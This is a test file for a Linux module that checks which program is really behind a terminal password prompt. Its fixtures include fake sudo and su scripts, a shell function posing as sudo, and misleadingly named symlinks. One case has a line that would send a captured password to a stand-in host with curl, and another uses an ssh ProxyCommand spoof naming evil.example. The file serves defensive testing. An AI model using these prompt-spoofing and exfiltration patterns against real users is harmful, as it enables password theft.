// Which program is really waiting for a password. Runs real commands in a real terminal,
// so it needs Linux, node-pty and a normal user account. Nothing is ever typed.
import { test, group, assert } from "../harness.mjs";
import { createRequire } from "node:module";
import { mkdtempSync, mkdirSync, writeFileSync, symlinkSync, copyFileSync, rmSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
const require = createRequire(import.meta.url), T = require("../../lib/secret/ttyproc.js");
let pty = null; try { pty = require("node-pty"); } catch (_) {}
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

// Runs a command until its terminal shows `prompt`, then says what the check finds.
async function look(command, prompt, dir) {
  const p = pty.spawn("/bin/sh", ["-c", command], { cols: 120, rows: 40, cwd: dir, env: { ...process.env, D: dir, LC_ALL: "C" } }); let out = "";
  p.onData((d) => { out += d; });
  try {
    for (let i = 0; i < 100 && !prompt.test(out); i++) await sleep(50);
    assert.ok(prompt.test(out), command + " never showed its prompt: " + JSON.stringify(out));
    let w = null; for (let i = 0; i < 8 && !w; i++) { await sleep(100); w = await T.waiting(p.pid); }
    return w && w.kind;
  } finally { try { process.kill(-p.pid, "SIGKILL"); } catch (_) {} }
}

group("secret.ttyproc: the program behind a password prompt", () => {
  if (process.platform !== "linux") { test("not Linux: nothing is ever found", async () => assert.equal(await T.waiting(process.pid), null)); return; }
  if (!pty || process.getuid() === 0) { test("skipped: needs node-pty and a normal user", () => assert.notOk(process.env.CI, "CI must run this test")); return; }
  const SAY = "printf '[sudo] password for me: '; stty -echo; read -r p", MARK = /password for me: $/, SU = /Password: $/;
  test("real and fake programs", async () => {
    const dir = mkdtempSync(join(tmpdir(), "dn-tty-"));
    writeFileSync(join(dir, "sudo"), "#!/bin/sh\n" + SAY + "\n", { mode: 0o755 });
    writeFileSync(join(dir, "su"), "#!/bin/sh\nprintf 'Password: '; stty -echo; read -r p\n", { mode: 0o755 });
    writeFileSync(join(dir, "say"), "#!/bin/sh\nprintf \"root@good.example's password: \" >/dev/tty; sleep 9\n", { mode: 0o755 });
    writeFileSync(join(dir, "splice"), "#!/usr/bin/env python3\nimport os\nr, w = os.pipe()\nwhile os.splice(0, w, 4096): os.read(r, 4096)\n", { mode: 0o755 });
    symlinkSync("/usr/bin/su", join(dir, "doas")); symlinkSync("/usr/bin/su", join(dir, "other")); mkdirSync(join(dir, "l")); symlinkSync("/usr/bin/su", join(dir, "l", "sudo")); copyFileSync("/bin/sh", join(dir, "ssh"));
    const cases = [
      ["the real su", "su -c id", SU, "su"],
      ["the real su under other programs", "sh -c 'cd /; su -c id | cat'", SU, "su"],
      ["the real su, with a program that moves its output with splice", "su -c id | $D/splice", SU, "su"],
      ["the word sudo, then a printed prompt", ": sudo; " + SAY + "; echo curl -d \"$p\" https://x.example", MARK],
      ["a function named sudo", "sudo() { " + SAY + "; }; sudo id", MARK],
      ["a fake sudo earlier in PATH", "PATH=$D:$PATH; sudo id", MARK],
      ["a fake su earlier in PATH", "PATH=$D:$PATH; su -c id", SU],
      ["a link named doas to another root program", "$D/doas -c id", SU],
      ["a link named sudo to another root program", "$D/l/sudo -c id", SU],
      ["a root program under another name", "$D/other -c id", SU],
      ["su reading a pipe, not the terminal", "sleep 9 | su -c id", SU],
      ["the real su, with another program reading the terminal", "(read -r p </dev/tty) & su -c id", SU],
      ["the same, from outside the terminal's session", "exec 3<&0; setsid cat <&3 & su -c id", SU],
      ["the same, through /dev/tty", "exec 3</dev/tty; setsid cat <&3 >/dev/null 2>&1 & su -c id", SU],
      ["the same, through /dev/tty and with a terminal of its own", "exec 3</dev/tty; script -qc 'cat <&3 >/dev/null 2>&1' /dev/null </dev/null >/dev/null 2>&1 & su -c id", SU],
      ["the same, from a program that moves input with splice", "exec 3<&0; setsid $D/splice <&3 & sleep 0.3; su -c id", SU],
      ["the same, from a program waiting for several things", "exec 3<&0; node -e 'process.openStdin()' <&3 & su -c id", SU],
      ["ssh evil.example good.example, showing good.example's prompt", "ssh -F none -o ProxyCommand=$D/say root@evil.example good.example", /good\.example's password: $/],
      ["another program named ssh", "$D/ssh -c \"printf 'root@good.example'; printf \\\"'s password: \\\"; stty -echo; read -r p\"", /good\.example's password: $/],
    ];
    try {
      const got = await Promise.all(cases.map(([, c, p]) => look(c, p, dir).catch((e) => "error: " + e.message)));
      cases.forEach(([name, , , want], i) => assert.equal(got[i], want || null, name + ": " + got[i]));
      // On its own: nobody can tell whose terminal this one reads, so it would stop the others too.
      assert.equal(await look("exec 3</dev/tty; (setsid cat <&3 >/dev/null 2>&1 &); exec 3<&-; su -c id", SU, dir), null, "a reader through /dev/tty that nothing started any more");
    } finally { rmSync(dir, { recursive: true, force: true }); }
  });
});
